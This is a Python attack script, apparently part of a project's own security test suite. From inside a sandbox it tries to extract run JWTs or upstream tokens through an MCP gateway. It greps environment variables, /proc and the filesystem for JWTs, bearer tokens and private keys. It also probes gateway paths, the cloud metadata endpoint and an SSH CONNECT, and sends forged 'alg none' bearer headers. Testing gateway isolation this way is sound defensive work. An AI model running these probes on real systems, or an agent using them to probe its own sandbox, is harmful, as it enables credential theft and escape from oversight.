"""Attack (Phase 2, second pass): from a sandbox, get the lease's run JWT or an exchanged upstream
token out of the MCP lane.

The box's MCP server is `http://gateway.factory.internal:<port>/mcp`. That name is the box's own
loopback, where the egress gateway's relay listens; the gateway adds the run JWT outside the box
and speaks TLS to the coordinator's MCP gateway. Modes:

- `recon`: the environment, every process the agent may read, and the filesystem, searched for
  anything shaped like a JWT, a bearer header or a private key; then the lane is asked for every
  path that might echo a credential or belong to the broker.
- `rpc`: the JSON-RPC requests in `argv[4]` (a JSON list of `{method, params, notify}`), one
  HTTP request each, as a harness would send them: in the session the gateway opens at
  `initialize`, or in the one named by `argv[5]`.

Self-contained (it is fed to `python3 -` over stdin). It prints one JSON object; the test judges.
"""

import glob
import json
import os
import re
import socket
import sys

MODE, AUTHORITY, PATH = sys.argv[1], sys.argv[2], sys.argv[3]
HOST, PORT = AUTHORITY.rsplit(":", 1)

JWT = re.compile(rb"eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}")
BEARER = re.compile(rb"[Bb]earer +[A-Za-z0-9._~+/=-]{20,}")
PRIVATE_KEY = re.compile(rb"-----BEGIN [A-Z ]*PRIVATE KEY-----")


def exchange(method, target, headers=(), body=b"", timeout=20):
    lines = [f"{method} {target} HTTP/1.1", f"Host: {AUTHORITY}"]
    lines += [f"{name}: {value}" for name, value in headers]
    if body or method == "POST":
        lines.append(f"Content-Length: {len(body)}")
    lines.append("Connection: close")
    payload = ("\r\n".join(lines) + "\r\n\r\n").encode("latin1") + body
    try:
        with socket.create_connection((HOST, int(PORT)), timeout) as sock:
            sock.sendall(payload)
            chunks = []
            try:
                while True:
                    chunk = sock.recv(65536)
                    if not chunk:
                        break
                    chunks.append(chunk)
            except TimeoutError:
                pass
    except OSError as error:
        return {"status": None, "error": type(error).__name__, "raw": ""}
    raw = b"".join(chunks).decode("latin1")
    first = raw.split("\r\n", 1)[0].split(" ")
    status = int(first[1]) if len(first) > 1 and first[1].isdigit() else None
    return {"status": status, "raw": raw[:4000]}


def rpc(method, params, ident, session=None, extra=()):
    headers = [("Content-Type", "application/json"), ("Accept", "application/json, text/event-stream"), *extra]
    if session:
        headers.append(("Mcp-Session-Id", session))
    body = json.dumps({"jsonrpc": "2.0", "id": ident, "method": method, "params": params}).encode()
    return exchange("POST", PATH, headers, body)


def session_of(answer):
    match = re.search(r"(?im)^mcp-session-id: *(\S+)", answer.get("raw", ""))
    return match.group(1) if match else None


INIT = {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "redteam", "version": "0"}}

if MODE == "rpc":
    import http.client

    session = sys.argv[5] if len(sys.argv) > 5 else None
    answers = []
    for index, step in enumerate(json.loads(sys.argv[4])):
        body = {"jsonrpc": "2.0", "method": step["method"], "params": step.get("params", {})}
        if not step.get("notify"):
            body["id"] = index + 1
        headers = {"Content-Type": "application/json", "Accept": "application/json, text/event-stream"}
        if session:
            headers["Mcp-Session-Id"] = session
        if step["method"] != "initialize":
            headers["MCP-Protocol-Version"] = INIT["protocolVersion"]
        answer = {"method": step["method"], "status": None}
        try:
            conn = http.client.HTTPConnection(HOST, int(PORT), timeout=30)
            conn.request("POST", PATH, json.dumps(body).encode(), headers)
            response = conn.getresponse()
            answer["status"] = response.status
            answer["type"] = response.getheader("content-type", "")
            session = response.getheader("mcp-session-id") or session
            text = ""
            if "text/event-stream" in answer["type"]:
                # The stream may stay open: stop at this request's own answer.
                while "message" not in answer:
                    line = response.readline()
                    if not line:
                        break
                    text += line.decode("utf-8", "replace")
                    if line.startswith(b"data:"):
                        try:
                            message = json.loads(line[5:])
                        except ValueError:
                            continue
                        if isinstance(message, dict) and message.get("id") == body.get("id"):
                            answer["message"] = message
            else:
                text = response.read(1 << 20).decode("utf-8", "replace")
                try:
                    answer["message"] = json.loads(text)
                except ValueError:
                    pass
            answer["raw"] = text[:4000]
            conn.close()
        except (OSError, http.client.HTTPException) as error:
            answer["error"] = type(error).__name__
        answers.append(answer)
    print(json.dumps({"answers": answers, "session": session}))
    sys.exit(0)

# recon
found = {"env": [], "proc": [], "files": []}
for name, value in os.environ.items():
    data = value.encode()
    if JWT.search(data) or BEARER.search(data) or PRIVATE_KEY.search(data):
        found["env"].append(name)
unreadable = 0
for path in glob.glob("/proc/[0-9]*/environ") + glob.glob("/proc/[0-9]*/cmdline"):
    try:
        with open(path, "rb") as handle:
            data = handle.read()
    except OSError:
        unreadable += 1
        continue
    if JWT.search(data) or BEARER.search(data):
        found["proc"].append(path)
image = ("/usr/", "/opt/", "/lib/", "/lib64/", "/bin/", "/sbin/", "/var/lib/dpkg/", "/etc/ssl/")
scanned = 0
for folder, dirs, files in os.walk("/", followlinks=False):
    dirs[:] = [d for d in dirs if os.path.join(folder, d) not in ("/proc", "/sys", "/dev")]
    for name in files:
        full = os.path.join(folder, name)
        try:
            if os.path.islink(full) or os.path.getsize(full) > 8 << 20:
                continue
            with open(full, "rb") as handle:
                data = handle.read()
        except OSError:
            continue
        scanned += 1
        if JWT.search(data) or (not full.startswith(image) and (BEARER.search(data) or PRIVATE_KEY.search(data))):
            found["files"].append(full)

# The lane, asked to give the credential back or to be the broker.
probes = {}
for method, target, headers in [
    ("GET", PATH, ()),
    ("TRACE", PATH, (("Max-Forwards", "0"),)),
    ("OPTIONS", PATH, ()),
    ("GET", "/", ()),
    ("POST", "/token", (("Content-Type", "application/x-www-form-urlencoded"),)),
    ("GET", "/run-jwks.json", ()),
    ("GET", "/.well-known/oauth-protected-resource", ()),
    ("GET", "/.well-known/oauth-authorization-server", ()),
    ("GET", "/config", ()),
    ("GET", "/config_dump", ()),
    ("GET", "/debug/pprof/", ()),
    ("GET", "/metrics", ()),
    ("GET", "/admin", ()),
    ("GET", "/healthz", ()),
    ("GET", PATH + "/../token", ()),
    ("GET", "http://169.254.169.254/latest/meta-data/", ()),
    ("CONNECT", "host.docker.internal:22", ()),
]:
    probes[f"{method} {target}"] = exchange(method, target, headers, b"grant_type=x" if target == "/token" else b"")
# Its own Authorization header, to see whose wins, and a second one beside it.
forged = "eyJhbGciOiJub25lIn0.eyJzdWIiOiJhdHRhY2tlciJ9.c2lnbmF0dXJl"
probes["initialize with a forged bearer"] = rpc("initialize", INIT, 1, extra=(("Authorization", f"Bearer {forged}"),))
probes["initialize with two bearers"] = rpc("initialize", INIT, 1, extra=(("Authorization", f"Bearer {forged}"), ("authorization", "Bearer x")))
probes["initialize"] = rpc("initialize", INIT, 1)
print(json.dumps({"found": found, "unreadable": unreadable, "scanned": scanned, "probes": probes, "forged": forged}))
